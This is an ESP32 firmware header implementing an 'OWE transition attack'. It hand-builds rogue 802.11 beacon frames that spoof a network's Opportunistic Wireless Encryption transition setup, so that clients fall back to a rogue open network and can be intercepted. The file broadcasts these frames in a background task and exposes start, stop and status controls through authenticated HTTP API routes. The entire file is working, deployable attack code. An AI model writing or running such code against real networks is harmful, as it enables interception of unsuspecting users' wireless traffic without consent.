#pragma once
// owe_attack.h — OWE (Opportunistic Wireless Encryption) transition attack.
// Targets OWE Transition Mode by advertising a rogue open SSID that spoofs
// the OWE hidden-network SSID, intercepting clients that fall back to open.
// Prefix: owa_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool owa_running = false;
static TaskHandle_t owa_task = nullptr;
static volatile uint32_t owa_errors = 0;
static char owa_target_ssid[33];
static char owa_hidden_ssid[33];
static uint8_t owa_spoof_bssid[6];
static uint8_t owa_ch = 6;
static uint32_t owa_sent = 0;

static String owa_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// Build rogue open beacon advertising OWE Transition Mode
static size_t owa_build_beacon(uint8_t *buf, const char *ssid, const char *hidden_ssid,
                               const uint8_t *bssid, uint8_t ch) {
  uint8_t *p = buf;
  uint8_t ssid_len = strlen(ssid);
  uint8_t hidden_len = strlen(hidden_ssid);

  *p++ = 0x80;
  *p++ = 0x00;  // beacon
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xff, 6);
  p += 6;  // RA=broadcast
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  memset(p, 0, 8);
  p += 8;  // timestamp
  *p++ = 0x64;
  *p++ = 0x00;  // 100 TU interval
  *p++ = 0x01;
  *p++ = 0x00;  // capabilities: ESS, open

  // SSID
  *p++ = 0x00;
  *p++ = ssid_len;
  memcpy(p, ssid, ssid_len);
  p += ssid_len;

  // Supported Rates
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8b;
  *p++ = 0x96;
  *p++ = 0x0c;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;

  // DS Parameter Set
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = ch;

  // RSN element: AKM OWE (18 = 0x12)
  *p++ = 0x30;
  *p++ = 0x14;  // RSN, length 20
  *p++ = 0x01;
  *p++ = 0x00;  // version 1
  *p++ = 0x00;
  *p++ = 0x0f;
  *p++ = 0xac;
  *p++ = 0x04;  // group cipher: CCMP
  *p++ = 0x01;
  *p++ = 0x00;  // pairwise count
  *p++ = 0x00;
  *p++ = 0x0f;
  *p++ = 0xac;
  *p++ = 0x04;  // pairwise: CCMP
  *p++ = 0x01;
  *p++ = 0x00;  // AKM count
  *p++ = 0x00;
  *p++ = 0x0f;
  *p++ = 0xac;
  *p++ = 0x12;  // AKM: OWE (18)
  *p++ = 0x00;
  *p++ = 0x00;  // RSN caps

  // OWE Transition Mode element (vendor specific, ID=221)
  // OUI: 00:50:F2, type: OWE-Transition (use 00:0F:AC + type 20 for draft)
  if (hidden_len > 0) {
    *p++ = 221;
    *p++ = (uint8_t)(4 + 6 + 1 + 1 + hidden_len);
    *p++ = 0x50;
    *p++ = 0x6f;
    *p++ = 0x9a;  // Wi-Fi Alliance OUI
    *p++ = 0x1c;  // OWE Transition element type
    // Hidden network BSSID (fake, next index)
    uint8_t hidden_bssid[6];
    memcpy(hidden_bssid, bssid, 6);
    hidden_bssid[5] ^= 0x01;
    memcpy(p, hidden_bssid, 6);
    p += 6;
    *p++ = ch;  // hidden network operating class
    *p++ = hidden_len;
    memcpy(p, hidden_ssid, hidden_len);
    p += hidden_len;
  }

  return (size_t)(p - buf);
}

static void owa_run(void *) {
  uint8_t frame[256];
  owa_errors = 0;
  while (owa_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }
    size_t n = owa_build_beacon(frame, owa_target_ssid, owa_hidden_ssid, owa_spoof_bssid, owa_ch);
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err == ESP_OK)
      owa_sent++;
    else if (++owa_errors == 1)
      Serial.printf("[owe_attack] TX: %s\n", esp_err_to_name(err));
    vTaskDelay(pdMS_TO_TICKS(102));
  }
  owa_task = nullptr;
  vTaskDelete(nullptr);
}

static bool owa_start(const String &q) {
  String ssid = owa_get(q, "ssid");
  String hidden = owa_get(q, "hidden_ssid");
  if (!ssid.length())
    return false;

  strncpy(owa_target_ssid, ssid.c_str(), 32);
  owa_target_ssid[32] = 0;
  strncpy(owa_hidden_ssid, hidden.c_str(), 32);
  owa_hidden_ssid[32] = 0;

  String ch = owa_get(q, "ch");
  if (ch.length())
    owa_ch = ch.toInt();

  esp_fill_random(owa_spoof_bssid, 6);
  owa_spoof_bssid[0] = (owa_spoof_bssid[0] & 0xfe) | 0x02;

  owa_sent = 0;
  owa_errors = 0;
  owa_running = true;
  xTaskCreate(owa_run, "owe_attack", 4096, nullptr, 5, &owa_task);
  return true;
}

static void owa_stop() {
  owa_running = false;
}

static void owa_routes() {
  extern WebServer server;
  server.on("/api/owe_attack/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("owe_attack", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/owe_attack/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("owe_attack");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/owe_attack/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(owa_running ? 1 : 0) + ",\"sent\":" + String(owa_sent) +
                    ",\"ssid\":\"" + String(owa_target_ssid) + "\"" +
                    ",\"errors\":" + String(owa_errors) + "}");
  });
}
